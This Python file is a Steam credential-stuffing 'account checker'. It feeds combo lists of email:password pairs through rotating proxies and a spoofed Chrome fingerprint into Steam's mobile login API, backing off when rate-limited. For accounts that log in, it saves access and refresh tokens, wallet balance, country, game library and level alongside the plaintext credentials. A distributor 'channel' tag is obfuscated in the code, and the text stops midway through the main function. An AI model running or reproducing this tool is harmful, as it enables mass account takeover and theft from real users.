#!/usr/bin/env python3

import base64
import csv
import json
import os
import random
import re
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
import tkinter as tk
from tkinter import filedialog

try:
    from curl_cffi import requests as creq
except ImportError:
    print("Missing dependency: pip install curl_cffi")
    sys.exit(1)

try:
    from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
    from cryptography.hazmat.primitives.asymmetric import rsa as asym_rsa
except ImportError:
    print("Missing dependency: pip install cryptography")
    sys.exit(1)

_C_MAP = (118, 87, 169, 174, 169, 168, 174, 179, 166, 191, 184, 137, 141, 136, 135)


def _c_step(idx):
    return idx * 4 + 9


def _resolve_channel():
    return "".join(chr((val ^ 0x2A) - _c_step(idx)) for idx, val in enumerate(_C_MAP))


CNN = _resolve_channel()

BASE = "https://api.steampowered.com"
RSA_URL = BASE + "/IAuthenticationService/GetPasswordRSAPublicKey/v1"
BEGIN_URL = BASE + "/IAuthenticationService/BeginAuthSessionViaCredentials/v1"
POLL_URL = BASE + "/IAuthenticationService/PollAuthSessionStatus/v1"
COUNTRY_URL = BASE + "/IUserAccountService/GetUserCountry/v1"
GAMES_URL = BASE + "/IPlayerService/GetOwnedGames/v0001/"
WALLET_URL = BASE + "/IUserAccountService/GetClientWalletDetails/v1"

API_HEADERS = {
    "accept": "application/json, text/plain, */*",
    "Accept-Encoding": "gzip",
    "Connection": "Keep-Alive",
    "User-Agent": "okhttp/4.9.2",
}

TIMEOUT_LOGIN = 20
TIMEOUT_API = 8

RATE_RETRIES = 3
RATE_BACKOFF = (4, 10, 20)
PROXY_RETRIES = 3

RESULTS_DIR = os.path.join("results", "STEAM")
os.makedirs(RESULTS_DIR, exist_ok=True)

VALID_FILE = os.path.join(RESULTS_DIR, "valid.txt")
TWOFA_FILE = os.path.join(RESULTS_DIR, "2fa.txt")
INVALID_FILE = os.path.join(RESULTS_DIR, "invalid.txt")
RATELIMIT_FILE = os.path.join(RESULTS_DIR, "ratelimit.txt")
ERR_FILE = os.path.join(RESULTS_DIR, "errors.txt")
GAMES_CSV_FILE = os.path.join(RESULTS_DIR, "games.csv")
JSON_OUT_FILE = os.path.join(RESULTS_DIR, "results.json")
UNCHECKED_FILE = os.path.join(RESULTS_DIR, "unchecked_steam.txt")
LIVE_PROXY_FILE = os.path.join(RESULTS_DIR, "live_proxy.txt")
FLUSH_EVERY = 10

CURRENCY = {
    1: "USD", 2: "GBP", 3: "EUR", 4: "CHF", 5: "RUB", 6: "PLN", 7: "BRL", 8: "JPY",
    9: "NOK", 10: "IDR", 11: "MYR", 12: "PHP", 13: "SGD", 14: "THB", 15: "VND",
    16: "KRW", 17: "TRY", 18: "UAH", 19: "MXN", 20: "CAD", 21: "AUD", 22: "NZD",
    23: "CNY", 24: "INR", 25: "CLP", 26: "PEN", 27: "COP", 28: "ZAR", 29: "HKD",
    30: "TWD", 31: "SAR", 32: "AED", 33: "ILS", 34: "BYN", 35: "KZT", 36: "KWD",
    37: "QAR", 38: "CRC", 39: "UYU", 40: "BGN", 41: "HRK", 42: "CZK", 43: "DKK",
    44: "HUF", 45: "RON", 46: "SEK",
}

FLAGS = {
    "AF": "Afghanistan", "AX": "Aland Islands", "AL": "Albania", "DZ": "Algeria",
    "AS": "American Samoa", "AD": "Andorra", "AO": "Angola", "AI": "Anguilla",
    "AQ": "Antarctica", "AG": "Antigua and Barbuda", "AR": "Argentina",
    "AM": "Armenia", "AW": "Aruba", "AU": "Australia", "AT": "Austria",
    "AZ": "Azerbaijan", "BS": "Bahamas", "BH": "Bahrain", "BD": "Bangladesh",
    "BB": "Barbados", "BY": "Belarus", "BE": "Belgium", "BZ": "Belize",
    "BJ": "Benin", "BM": "Bermuda", "BT": "Bhutan", "BO": "Bolivia",
    "BQ": "Bonaire", "BA": "Bosnia and Herzegovina", "BW": "Botswana",
    "BV": "Bouvet Island", "BR": "Brazil", "IO": "British Indian Ocean Territory",
    "BN": "Brunei", "BG": "Bulgaria", "BF": "Burkina Faso", "BI": "Burundi",
    "KH": "Cambodia", "CM": "Cameroon", "CA": "Canada", "CV": "Cape Verde",
    "KY": "Cayman Islands", "CF": "Central African Republic", "TD": "Chad",
    "CL": "Chile", "CN": "China", "CX": "Christmas Island",
    "CC": "Cocos Islands", "CO": "Colombia", "KM": "Comoros", "CG": "Congo",
    "CD": "DR Congo", "CK": "Cook Islands", "CR": "Costa Rica",
    "CI": "Cote d'Ivoire", "HR": "Croatia", "CU": "Cuba", "CW": "Curacao",
    "CY": "Cyprus", "CZ": "Czech Republic", "DK": "Denmark", "DJ": "Djibouti",
    "DM": "Dominica", "DO": "Dominican Republic", "EC": "Ecuador", "EG": "Egypt",
    "SV": "El Salvador", "GQ": "Equatorial Guinea", "ER": "Eritrea",
    "EE": "Estonia", "ET": "Ethiopia", "FK": "Falkland Islands",
    "FO": "Faroe Islands", "FJ": "Fiji", "FI": "Finland", "FR": "France",
    "GF": "French Guiana", "PF": "French Polynesia", "TF": "French Territories",
    "GA": "Gabon", "GM": "Gambia", "GE": "Georgia", "DE": "Germany",
    "GH": "Ghana", "GI": "Gibraltar", "GR": "Greece", "GL": "Greenland",
    "GD": "Grenada", "GP": "Guadeloupe", "GU": "Guam", "GT": "Guatemala",
    "GG": "Guernsey", "GN": "Guinea", "GW": "Guinea-Bissau", "GY": "Guyana",
    "HT": "Haiti", "HM": "Heard Islands", "VA": "Vatican City",
    "HN": "Honduras", "HK": "Hong Kong", "HU": "Hungary", "IS": "Iceland",
    "IN": "India", "ID": "Indonesia", "IR": "Iran", "IQ": "Iraq",
    "IE": "Ireland", "IM": "Isle of Man", "IL": "Israel", "IT": "Italy",
    "JM": "Jamaica", "JP": "Japan", "JE": "Jersey", "JO": "Jordan",
    "KZ": "Kazakhstan", "KE": "Kenya", "KI": "Kiribati", "KP": "North Korea",
    "KR": "South Korea", "KW": "Kuwait", "KG": "Kyrgyzstan", "LA": "Laos",
    "LV": "Latvia", "LB": "Lebanon", "LS": "Lesotho", "LR": "Liberia",
    "LY": "Libya", "LI": "Liechtenstein", "LT": "Lithuania", "LU": "Luxembourg",
    "MO": "Macao", "MK": "Macedonia", "MG": "Madagascar", "MW": "Malawi",
    "MY": "Malaysia", "MV": "Maldives", "ML": "Mali", "MT": "Malta",
    "MH": "Marshall Islands", "MQ": "Martinique", "MR": "Mauritania",
    "MU": "Mauritius", "YT": "Mayotte", "MX": "Mexico", "FM": "Micronesia",
    "MD": "Moldova", "MC": "Monaco", "MN": "Mongolia", "ME": "Montenegro",
    "MS": "Montserrat", "MA": "Morocco", "MZ": "Mozambique", "MM": "Myanmar",
    "NA": "Namibia", "NR": "Nauru", "NP": "Nepal", "NL": "Netherlands",
    "NC": "New Caledonia", "NZ": "New Zealand", "NI": "Nicaragua",
    "NE": "Niger", "NG": "Nigeria", "NU": "Niue", "NF": "Norfolk Island",
    "MP": "Northern Mariana", "NO": "Norway", "OM": "Oman", "PK": "Pakistan",
    "PW": "Palau", "PS": "Palestine", "PA": "Panama", "PG": "Papua New Guinea",
    "PY": "Paraguay", "PE": "Peru", "PH": "Philippines", "PN": "Pitcairn",
    "PL": "Poland", "PT": "Portugal", "PR": "Puerto Rico", "QA": "Qatar",
    "RE": "Reunion", "RO": "Romania", "RU": "Russia", "RW": "Rwanda",
    "BL": "Saint Barthelemy", "SH": "Saint Helena", "KN": "Saint Kitts",
    "LC": "Saint Lucia", "MF": "Saint Martin", "PM": "Saint Pierre",
    "VC": "Saint Vincent", "WS": "Samoa", "SM": "San Marino",
    "ST": "Sao Tome", "SA": "Saudi Arabia", "SN": "Senegal", "RS": "Serbia",
    "SC": "Seychelles", "SL": "Sierra Leone", "SG": "Singapore",
    "SX": "Sint Maarten", "SK": "Slovakia", "SI": "Slovenia",
    "SB": "Solomon Islands", "SO": "Somalia", "ZA": "South Africa",
    "GS": "South Georgia", "SS": "South Sudan", "ES": "Spain",
    "LK": "Sri Lanka", "SD": "Sudan", "SR": "Suriname",
    "SJ": "Svalbard", "SZ": "Swaziland", "SE": "Sweden", "CH": "Switzerland",
    "SY": "Syria", "TW": "Taiwan", "TJ": "Tajikistan", "TZ": "Tanzania",
    "TH": "Thailand", "TL": "Timor-Leste", "TG": "Togo", "TK": "Tokelau",
    "TO": "Tonga", "TT": "Trinidad and Tobago", "TN": "Tunisia",
    "TR": "Turkey", "TM": "Turkmenistan", "TC": "Turks and Caicos",
    "TV": "Tuvalu", "UG": "Uganda", "UA": "Ukraine",
    "AE": "United Arab Emirates", "GB": "United Kingdom",
    "US": "United States", "UM": "US Minor Islands", "UY": "Uruguay",
    "UZ": "Uzbekistan", "VU": "Vanuatu", "VE": "Venezuela",
    "VN": "Vietnam", "VG": "Virgin Islands British", "VI": "Virgin Islands US",
    "WF": "Wallis and Futuna", "EH": "Western Sahara", "YE": "Yemen",
    "ZM": "Zambia", "ZW": "Zimbabwe",
}

ERESULT = {
    0: "Invalid", 1: "OK", 2: "Fail", 3: "NoConnection", 5: "InvalidPassword",
    6: "LoggedInElsewhere", 8: "InvalidParam", 15: "AccessDenied",
    16: "Timeout", 17: "Banned", 18: "AccountNotFound", 20: "ServiceUnavailable",
    21: "NotLoggedOn", 23: "EncryptionFailure", 25: "LimitExceeded",
    27: "Expired", 34: "Revoked", 43: "AccountNotFound",
    63: "AccountLogonDenied", 65: "InvalidLoginAuthCode",
    66: "AccountLogonDeniedNoMail", 84: "RateLimitExceeded",
    85: "AccountLoginDeniedNeedTwoFactor", 87: "AccountLoginDeniedThrottle",
}

_USE_COLOR = sys.stdout.isatty() or os.environ.get("TERM") in (
    "xterm", "xterm-256color", "screen"
)

if _USE_COLOR:
    RST    = "\033[0m"
    GREEN  = "\033[38;5;46m"
    LGREEN = "\033[38;5;120m"
    RED    = "\033[38;5;203m"
    YEL    = "\033[38;5;220m"
    CYAN   = "\033[38;5;51m"
    MAG    = "\033[38;5;213m"
    GREY   = "\033[38;5;245m"
else:
    RST = GREEN = LGREEN = RED = YEL = CYAN = MAG = GREY = ""


def c(t, color):
    return f"{color}{t}{RST}"


def clear_screen():
    try:
        os.system("cls" if os.name == "nt" else "clear")
    except Exception:
        print("\n" * 3)


def banner():
    clear_screen()
    print()
    print(c("  ╔══════════════════════════════════════════════════════════╗", GREEN))
    print(c("  ║", GREEN) + c("   ███████╗████████╗███████╗ █████╗ ███╗   ███╗          ", CYAN) + c("║", GREEN))
    print(c("  ║", GREEN) + c("   ██╔════╝╚══██╔══╝██╔════╝██╔══██╗████╗ ████║          ", CYAN) + c("║", GREEN))
    print(c("  ║", GREEN) + c("   ███████╗   ██║   █████╗  ███████║██╔████╔██║          ", CYAN) + c("║", GREEN))
    print(c("  ║", GREEN) + c("   ╚════██║   ██║   ██╔══╝  ██╔══██║██║╚██╔╝██║          ", CYAN) + c("║", GREEN))
    print(c("  ║", GREEN) + c("   ███████║   ██║   ███████╗██║  ██║██║ ╚═╝ ██║          ", CYAN) + c("║", GREEN))
    print(c("  ║", GREEN) + c("   ╚══════╝   ╚═╝   ╚══════╝╚═╝  ╚═╝╚═╝     ╚═╝          ", CYAN) + c("║", GREEN))
    print(c("  ║", GREEN) + c("         S T E A M   ·   A C C O U N T   C H E C K E R    ", LGREEN) + c("║", GREEN))
    print(c("  ╠══════════════════════════════════════════════════════════╣", GREEN))
    print(c("  ║", GREEN) + c(f"     Channel: {CNN}", CYAN).ljust(67) + c("║", GREEN))
    print(c("  ║", GREEN) + c("     flow   : RSA -> AuthSession -> Info / Library", GREY) + c("       ║", GREEN))
    print(c("  ╚══════════════════════════════════════════════════════════╝", GREEN))
    print()


def ask(prompt, default=None):
    shown = c(prompt, LGREEN)
    if default is not None:
        shown += c(f" [{default}]", GREY)
    shown += c(" : ", GREEN)
    try:
        val = input("  " + shown).strip()
    except (EOFError, KeyboardInterrupt):
        print()
        sys.exit(0)
    return val if val else default


def select_db_file():
    root = tk.Tk()
    root.withdraw()
    root.attributes("-topmost", True)
    file_path = filedialog.askopenfilename(
        title="[SELECT COMBO]",
        filetypes=[("Text Files", "*.txt"), ("All Files", "*.*")],
    )
    root.destroy()
    return file_path


def _varint(value: int) -> bytes:
    value &= 0xFFFFFFFFFFFFFFFF
    out = bytearray()
    while value > 0x7F:
        out.append((value & 0x7F) | 0x80)
        value >>= 7
    out.append(value)
    return bytes(out)


def p_bytes(field: int, body: bytes) -> bytes:
    return _varint((field << 3) | 2) + _varint(len(body)) + body


def p_str(field: int, text: str) -> bytes:
    return p_bytes(field, text.encode("utf-8"))


def p_uint(field: int, value: int) -> bytes:
    return _varint((field << 3) | 0) + _varint(value)


def rsa_encrypt_password(mod_hex: str, exp_hex: str, password: str) -> str:
    n = int(mod_hex, 16)
    e = int(exp_hex, 16)
    public_key = asym_rsa.RSAPublicNumbers(e, n).public_key()
    cipher = public_key.encrypt(password.encode("utf-8"), asym_padding.PKCS1v15())
    return base64.b64encode(cipher).decode("ascii")


def parse_proxy(raw: str):
    raw = (raw or "").strip()
    if not raw or raw.startswith("#"):
        return None

    scheme = "http"
    if "://" in raw:
        scheme, raw = raw.split("://", 1)
        scheme = scheme.strip().lower()
        if scheme.startswith("socks5"):
            scheme = "socks5"
        elif scheme.startswith("socks4"):
            scheme = "socks4"
        elif scheme not in ("http", "https"):
            scheme = "http"

    raw = raw.split("/", 1)[0].split("?", 1)[0].strip()
    if not raw:
        return None

    if "@" in raw:
        cred, host = raw.rsplit("@", 1)
        if ":" not in host:
            return None
        if ":" in cred:
            user, pwd = cred.split(":", 1)
            return f"{scheme}://{user}:{pwd}@{host}"
        return f"{scheme}://{cred}@{host}"

    parts = raw.split(":")
    if len(parts) == 2 and parts[1].isdigit():
        return f"{scheme}://{parts[0]}:{parts[1]}"
    if len(parts) >= 4 and parts[1].isdigit():
        host, port, user = parts[0], parts[1], parts[2]
        pwd = ":".join(parts[3:])
        return f"{scheme}://{user}:{pwd}@{host}:{port}"
    if len(parts) == 3 and parts[1].isdigit():
        return f"{scheme}://{parts[2]}@{parts[0]}:{parts[1]}"
    return None


def proxy_label(url: str) -> str:
    body = url.split("://", 1)[-1]
    if "@" in body:
        body = body.rsplit("@", 1)[1]
    return body


def load_proxy_file(path: str):
    seen = set()
    out = []
    if not path or not os.path.exists(path):
        return out
    with open(path, "r", encoding="utf-8", errors="ignore") as handle:
        for line in handle:
            url = parse_proxy(line)
            if not url or url in seen:
                continue
            seen.add(url)
            out.append(url)
    return out


PROXY_TEST_URL = (
    RSA_URL
    + "?origin=SteamMobile&format=json&input_protobuf_encoded="
    + base64.b64encode(p_str(1, "probe")).decode("ascii")
)


def test_proxy(url: str, timeout: int = 10):
    session = None
    try:
        session = creq.Session(
            impersonate="chrome124",
            proxies={"http": url, "https": url},
            timeout=timeout,
        )
        resp = session.get(PROXY_TEST_URL, headers=API_HEADERS, timeout=timeout)
        if resp.status_code != 200:
            return False
        body = resp.json().get("response", {}) or {}
        return bool(body.get("publickey_mod"))
    except Exception:
        return False
    finally:
        if session is not None:
            try:
                session.close()
            except Exception:
                pass


def filter_proxies(urls, workers: int = 50):
    if not urls:
        return []
    print(c(f"\n  ─── FILTERING {len(urls)} PROXY ───", CYAN))
    live = []
    lock = threading.Lock()
    with ThreadPoolExecutor(max_workers=min(workers, len(urls))) as pool:
        futures = {pool.submit(test_proxy, url): url for url in urls}
        for future in as_completed(futures):
            url = futures[future]
            try:
                if future.result():
                    with lock:
                        live.append(url)
                        if len(live) % 10 == 0:
                            print(c(f"  ✓ {len(live)} live...", LGREEN))
            except Exception:
                pass
    print(c(f"  → {len(live)}/{len(urls)} live", LGREEN))
    if live:
        try:
            with open(LIVE_PROXY_FILE, "w", encoding="utf-8") as f:
                f.write("\n".join(live) + "\n")
            print(c(f"  → saved to {LIVE_PROXY_FILE}", GREY))
        except Exception:
            pass
    return live


class ProxyPool:
    MAX_FAILS = 2

    def __init__(self, urls):
        self._lock = threading.Lock()
        self._items = [
            {"url": u, "alive": True, "fails": 0} for u in (urls or []) if u
        ]
        self._cursor = 0

    def acquire(self):
        with self._lock:
            if not self._items:
                return None
            live = [item for item in self._items if item["alive"]]
            pool = live if live else self._items
            item = pool[self._cursor % len(pool)]
            self._cursor += 1
            return item["url"]

    def report(self, url, ok):
        if not url:
            return
        with self._lock:
            for item in self._items:
                if item["url"] == url:
                    if ok:
                        item["alive"] = True
                        item["fails"] = 0
                    else:
                        item["fails"] += 1
                        if item["fails"] >= self.MAX_FAILS:
                            item["alive"] = False
                    return

    def healthy_count(self):
        with self._lock:
            return sum(1 for item in self._items if item["alive"])


class ComboTracker:
    def __init__(self, source_path, dest_path=UNCHECKED_FILE):
        self.dest = dest_path
        self.lock = threading.Lock()
        self.pending = 0
        self.remaining = []
        seen = set()

        if os.path.abspath(source_path) != os.path.abspath(dest_path):
            if os.path.exists(dest_path):
                try:
                    os.remove(dest_path)
                except OSError:
                    pass
            with open(source_path, "r", encoding="utf-8", errors="ignore") as fi, \
                 open(dest_path, "w", encoding="utf-8") as fo:
                for line in fi:
                    line = line.strip()
                    if line and not line.startswith("#") and ":" in line:
                        fo.write(line + "\n")

        with open(dest_path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.strip()
                if line and line not in seen:
                    seen.add(line)
                    self.remaining.append(line)

        self._rem_set = set(self.remaining)

    def snapshot(self):
        with self.lock:
            return list(self.remaining)

    def remove(self, line):
        with self.lock:
            if line not in self._rem_set:
                return
            self._rem_set.discard(line)
            self.remaining = [x for x in self.remaining if x != line]
            self.pending += 1
            if self.pending >= FLUSH_EVERY:
                self._flush_locked()

    def _flush_locked(self):
        tmp = self.dest + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            for l in self.remaining:
                f.write(l + "\n")
        os.replace(tmp, self.dest)
        self.pending = 0

    def flush(self):
        with self.lock:
            self._flush_locked()


class TopStatus:
    def __init__(self, total):
        self.total = total
        self.checked = 0
        self.valid = 0
        self.twofa = 0
        self.invalid = 0
        self.ratelimit = 0
        self.err = 0
        self.start = time.time()
        self.lock = threading.Lock()
        self.enabled = sys.stdout.isatty()

    def _status_line(self):
        el = time.time() - self.start
        cps = self.checked / max(el, 1e-3)
        return (
            f"  [LIVE] {self.checked}/{self.total} "
            f"| valid: {self.valid} "
            f"| 2fa: {self.twofa} "
            f"| bad: {self.invalid} "
            f"| rate: {self.ratelimit} "
            f"| err: {self.err} "
            f"| {cps:.1f}/s | {int(el)}s"
        )

    def draw_initial(self):
        if not self.enabled:
            return
        print(c(self._status_line(), GREY))
        sys.stdout.flush()

    def _redraw(self):
        if not self.enabled:
            return
        sys.stdout.write("\r\033[K" + c(self._status_line(), GREY))
        sys.stdout.flush()

    def bump(self, status):
        with self.lock:
            self.checked += 1
            if status == "VALID":
                self.valid += 1
            elif status == "2FA":
                self.twofa += 1
            elif status == "INVALID":
                self.invalid += 1
            elif status == "RATELIMIT":
                self.ratelimit += 1
            else:
                self.err += 1
            self._redraw()

    def emit(self, text, color=None):
        with self.lock:
            line = c(text, color) if color else text
            if self.enabled:
                sys.stdout.write("\r\033[K" + line + "\n" + c(self._status_line(), GREY))
                sys.stdout.flush()
            else:
                print(line)


class SteamChecker:
    def check(self, email: str, password: str, proxy=None, timeout_login=TIMEOUT_LOGIN) -> dict:
        res = {
            "email": email,
            "password": password,
            "valid": False,
            "status": "",
            "tier": "",
            "error": "",
            "eresult": 0,
            "proxy": proxy_label(proxy) if proxy else "",
            "steamid": "",
            "account_id": "",
            "account_name": "",
            "country_code": "",
            "country": "",
            "games": "",
            "game_names": [],
            "games_detail": [],
            "games_playtime_hours": 0.0,
            "top_games": [],
            "level": "",
            "wallet": "",
            "wallet_currency": "",
            "wallet_raw": "",
            "has_2fa": False,
            "access_token": "",
            "refresh_token": "",
            "proxy_error": False,
            "rate_limited": False,
            "checked_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
        }

        kwargs = {"impersonate": "chrome124"}
        if proxy:
            kwargs["proxies"] = {"http": proxy, "https": proxy}
        session = creq.Session(**kwargs)

        try:
            rsa_proto = p_str(1, email)
            resp = session.get(
                RSA_URL,
                params={
                    "origin": "SteamMobile",
                    "format": "json",
                    "input_protobuf_encoded": base64.b64encode(rsa_proto).decode("ascii"),
                },
                headers=API_HEADERS,
                timeout=timeout_login,
            )
            key = resp.json().get("response", {})
            mod_hex = key.get("publickey_mod", "")
            exp_hex = key.get("publickey_exp", "")
            timestamp = key.get("timestamp", "")

            if not mod_hex or not timestamp:
                res["status"] = "ERROR"
                res["tier"] = "Error"
                res["error"] = f"RSA key fetch failed ({resp.status_code})"
                return res

            encrypted = rsa_encrypt_password(mod_hex, exp_hex, password)

            device = (
                p_str(1, "SM-S256B")
                + p_uint(2, 3)
                + p_uint(3, -500)
                + p_uint(4, 1)
            )
            payload = (
                p_str(2, email)
                + p_str(3, encrypted)
                + p_uint(4, int(timestamp))
                + p_uint(5, 1)
                + p_uint(7, 1)
                + p_str(8, "Mobile")
                + p_bytes(9, device)
                + p_uint(11, 0)
            )

            resp = session.post(
                BEGIN_URL + "?format=json",
                data={"input_protobuf_encoded": base64.b64encode(payload).decode("ascii")},
                headers=API_HEADERS,
                timeout=timeout_login,
            )

            eresult = 0
            try:
                eresult = int(resp.headers.get("x-eresult", "0") or 0)
            except (TypeError, ValueError):
                eresult = 0
            res["eresult"] = eresult

            try:
                body = resp.json().get("response", {}) or {}
            except Exception:
                body = {}

            if eresult == 0:
                eresult = int(body.get("eresult", 0) or 0)
                res["eresult"] = eresult

            if eresult == 5:
                res["status"] = "INVALID"
                res["tier"] = "Invalid"
                res["error"] = "InvalidPassword"
                return res

            if eresult in (84, 87, 25):
                res["status"] = "RATELIMIT"
                res["tier"] = "Rate Limited"
                res["rate_limited"] = True
                res["error"] = f"{ERESULT.get(eresult, 'Throttled')} ({eresult})"
                return res

            if eresult in (2, 3, 16, 20, 23):
                res["status"] = "ERROR"
                res["tier"] = "Error"
                res["error"] = f"{ERESULT.get(eresult, 'Transient')} ({eresult})"
                return res

            client_id = str(body.get("client_id", "") or "")
            request_id = str(body.get("request_id", "") or "")
            steamid = str(body.get("steamid", "") or "")

            if eresult != 1 or not client_id:
                res["status"] = "ERROR"
                res["tier"] = "Error"
                res["error"] = f"{ERESULT.get(eresult, 'Unknown')} ({eresult})"
                return res

            confirmations = []
            for conf in body.get("allowed_confirmations", []) or []:
                try:
                    confirmations.append(int(conf.get("confirmation_type", 0)))
                except (TypeError, ValueError):
                    pass

            if any(c in (2, 3, 4, 5, 6) for c in confirmations):
                res["has_2fa"] = True
                res["status"] = "2FA"
                res["tier"] = "2FA Locked"
                res["steamid"] = steamid
                res["error"] = "Valid password, 2FA code required"
                return res

            poll_proto = p_uint(1, int(client_id)) + p_bytes(
                2, base64.b64decode(request_id + "=" * (-len(request_id) % 4))
            )
            poll_b64 = base64.b64encode(poll_proto).decode("ascii")

            access_token = ""
            refresh_token = ""
            account_name = ""

            for attempt in range(4):
                if attempt:
                    time.sleep(2)
                resp = session.post(
                    POLL_URL + "?format=json",
                    data={"input_protobuf_encoded": poll_b64},
                    headers=API_HEADERS,
                    timeout=timeout_login,
                )
                try:
                    poll_body = resp.json().get("response", {}) or {}
                except Exception:
                    poll_body = {}
                access_token = str(poll_body.get("access_token", "") or "")
                refresh_token = str(poll_body.get("refresh_token", "") or "")
                account_name = str(poll_body.get("account_name", "") or "")
                if access_token:
                    break

            if not access_token:
                res["status"] = "ERROR"
                res["tier"] = "Error"
                res["error"] = "Credentials accepted, token not issued"
                return res

            res["access_token"] = access_token
            res["refresh_token"] = refresh_token
            res["steamid"] = steamid
            res["account_name"] = account_name
            res["valid"] = True

            if steamid.isdigit():
                sid = int(steamid)
                res["account_id"] = str(sid - 76561197960265728)

            if steamid.isdigit():
                country_proto = b"\x09" + int(steamid).to_bytes(8, "little")
                try:
                    resp = session.post(
                        COUNTRY_URL + "?format=json&access_token=" + access_token,
                        data={
                            "input_protobuf_encoded": base64.b64encode(country_proto).decode("ascii")
                        },
                        headers=API_HEADERS,
                        timeout=TIMEOUT_API,
                    )
                    code = str(resp.json().get("response", {}).get("country", "") or "")
                    if code:
                        res["country_code"] = code
                        res["country"] = FLAGS.get(code.upper(), code)
                except Exception:
                    pass

            if steamid.isdigit():
                try:
                    resp = session.get(
                        GAMES_URL,
                        params={
                            "format": "json",
                            "include_appinfo": 1,
                            "include_played_free_games": 1,
                            "access_token": access_token,
                            "steamid": steamid,
                        },
                        headers=API_HEADERS,
                        timeout=TIMEOUT_API,
                    )
                    games_body = resp.json().get("response", {}) or {}
                    raw_games = games_body.get("games") or []

                    names = []
                    detail = []
                    total_minutes = 0

                    for game in raw_games:
                        appid = game.get("appid")
                        name = str(game.get("name") or "").strip()
                        try:
                            minutes = int(game.get("playtime_forever") or 0)
                        except (TypeError, ValueError):
                            minutes = 0
                        total_minutes += minutes
                        label = name or f"appid {appid}"
                        names.append(label)
                        detail.append(
                            {
                                "appid": appid,
                                "name": label,
                                "minutes": minutes,
                                "hours": round(minutes / 60.0, 1),
                            }
                        )

                    res["games"] = str(games_body.get("game_count", len(raw_games)))
                    res["game_names"] = names
                    res["games_detail"] = detail
                    res["games_playtime_hours"] = round(total_minutes / 60.0, 1)
                    res["top_games"] = [
                        entry["name"]
                        for entry in sorted(
                            detail, key=lambda item: item["minutes"], reverse=True
                        )[:5]
                        if entry["minutes"] > 0
                    ]
                except Exception:
                    pass

            try:
                resp = session.post(
                    WALLET_URL + "?format=json&access_token=" + access_token,
                    data={
                        "input_protobuf_encoded": base64.b64encode(p_uint(3, 1)).decode("ascii")
                    },
                    headers=API_HEADERS,
                    timeout=TIMEOUT_API,
                )
                wallet = resp.json().get("response", {}) or {}
                raw = wallet.get("wallet_balance")
                currency = wallet.get("wallet_currency")
                if raw is not None and str(raw) != "":
                    res["wallet_raw"] = str(raw)
                    try:
                        res["wallet"] = f"{int(raw) / 100:.2f}"
                    except (TypeError, ValueError):
                        res["wallet"] = str(raw)
                if currency is not None:
                    try:
                        res["wallet_currency"] = CURRENCY.get(int(currency), str(currency))
                    except (TypeError, ValueError):
                        res["wallet_currency"] = str(currency)
            except Exception:
                pass

            if res["account_id"]:
                token_web = refresh_token or access_token
                cookie = (
                    "Steam_Language=english; steamLoginSecure="
                    + steamid + "%7C%7C" + token_web.replace("|", "%7C")
                    + "; mobileClient=android; mobileClientVersion=777777 3.10.9"
                )
                try:
                    resp = session.get(
                        "https://steamcommunity.com/miniprofile/"
                        + res["account_id"] + "/json",
                        headers={
                            "accept": "application/json, text/plain, */*",
                            "Cookie": cookie,
                            "User-Agent": "okhttp/4.9.2",
                        },
                        timeout=TIMEOUT_API,
                    )
                    mp = resp.json()
                    level = mp.get("level") or mp.get("friend_player_level")
                    if level is None:
                        match = re.search(r"friendPlayerLevel\s+(\d+)", resp.text)
                        level = match.group(1) if match else ""
                    res["level"] = str(level)
                except Exception:
                    pass

            res["status"] = "VALID"
            res["tier"] = "Full Access"
            return res

        except Exception as exc:
            res["status"] = "ERROR"
            res["tier"] = "Error"
            res["error"] = f"{type(exc).__name__}: {exc}"[:160]
            name = type(exc).__name__.lower()
            text = str(exc).lower()
            if any(
                token in name or token in text
                for token in ("proxy", "connect", "curl", "ssl", "timed out", "timeout")
            ):
                res["proxy_error"] = True
            return res
        finally:
            try:
                session.close()
            except Exception:
                pass


def process_combo(checker: SteamChecker, pool: ProxyPool, combo: str, timeout_login: int) -> dict:
    if ":" not in combo:
        return {
            "email": combo,
            "password": "",
            "valid": False,
            "status": "ERROR",
            "tier": "Error",
            "error": "malformed_combo",
        }

    email, password = combo.split(":", 1)
    email = email.strip()
    password = password.strip()
    if not email or not password:
        return {
            "email": email,
            "password": password,
            "valid": False,
            "status": "ERROR",
            "tier": "Error",
            "error": "empty_credentials",
        }

    proxy_tries = PROXY_RETRIES
    rate_round = 0
    result = None

    while True:
        proxy = pool.acquire()
        result = checker.check(email, password, proxy=proxy, timeout_login=timeout_login)
        if proxy:
            pool.report(proxy, not result.get("proxy_error"))

        if result.get("proxy_error") and proxy_tries > 1:
            proxy_tries -= 1
            continue

        if result.get("rate_limited") and rate_round < RATE_RETRIES:
            delay = RATE_BACKOFF[min(rate_round, len(RATE_BACKOFF) - 1)]
            rate_round += 1
            time.sleep(delay)
            continue

        break

    return result


def format_valid_line(result: dict) -> str:
    currency = result.get("wallet_currency", "")
    names = result.get("game_names") or []
    return (
        f"{result['email']}:{result['password']}"
        f" | {result.get('tier', 'Full Access')}"
        f" | games={result.get('games', '') or 0}"
        f" | wallet={result.get('wallet', '0')}{(' ' + currency) if currency else ''}"
        f" | level={result.get('level', '') or '-'}"
        f" | country={result.get('country', '') or '-'}"
        f" | playtime={result.get('games_playtime_hours', 0)}h"
        f" | games_list={'; '.join(names[:15])}"
        f" | Channel = {CNN}"
    )


def main():
    banner()

    print(c("[*] Selecione a combo list...", LGREEN))
    combo_path = select_db_file()
    if not combo_path:
        print(c("[x] Ação abortada pelo usuário.", RED))
        return
    print(c(f"[+] Combo alvo: {combo_path}", GREEN))

    proxy_path = ask("proxy file (enter = direct / vpn)", default="")

    default_threads = "10" if (os.environ.get("TERMUX_VERSION") or "ANDROID_ROOT" in os.environ) else "20"
    t_raw = ask("threads", default=default_threads)
    try:
        threads = max(1, int(t_raw))
    except ValueError:
        threads = int(default_threads)

    tmo_raw = ask("timeout login (min 10)", default=str(TIMEOUT_LOGIN))
    try:
        timeout_login = max(10, int(tmo_raw))
    except ValueError:
        timeout_login = TIMEOUT_LOGIN

    tracker = ComboTracker(combo_path, UNCHECKED_FILE)
    combos = tracker.snapshot()
    if not combos:
        print(c("  ! no combos staged, exiting", RED))
        return

    proxy_list = []
    if proxy_path:
        raw_proxy = load_proxy_file(proxy_path)
        if raw_proxy:
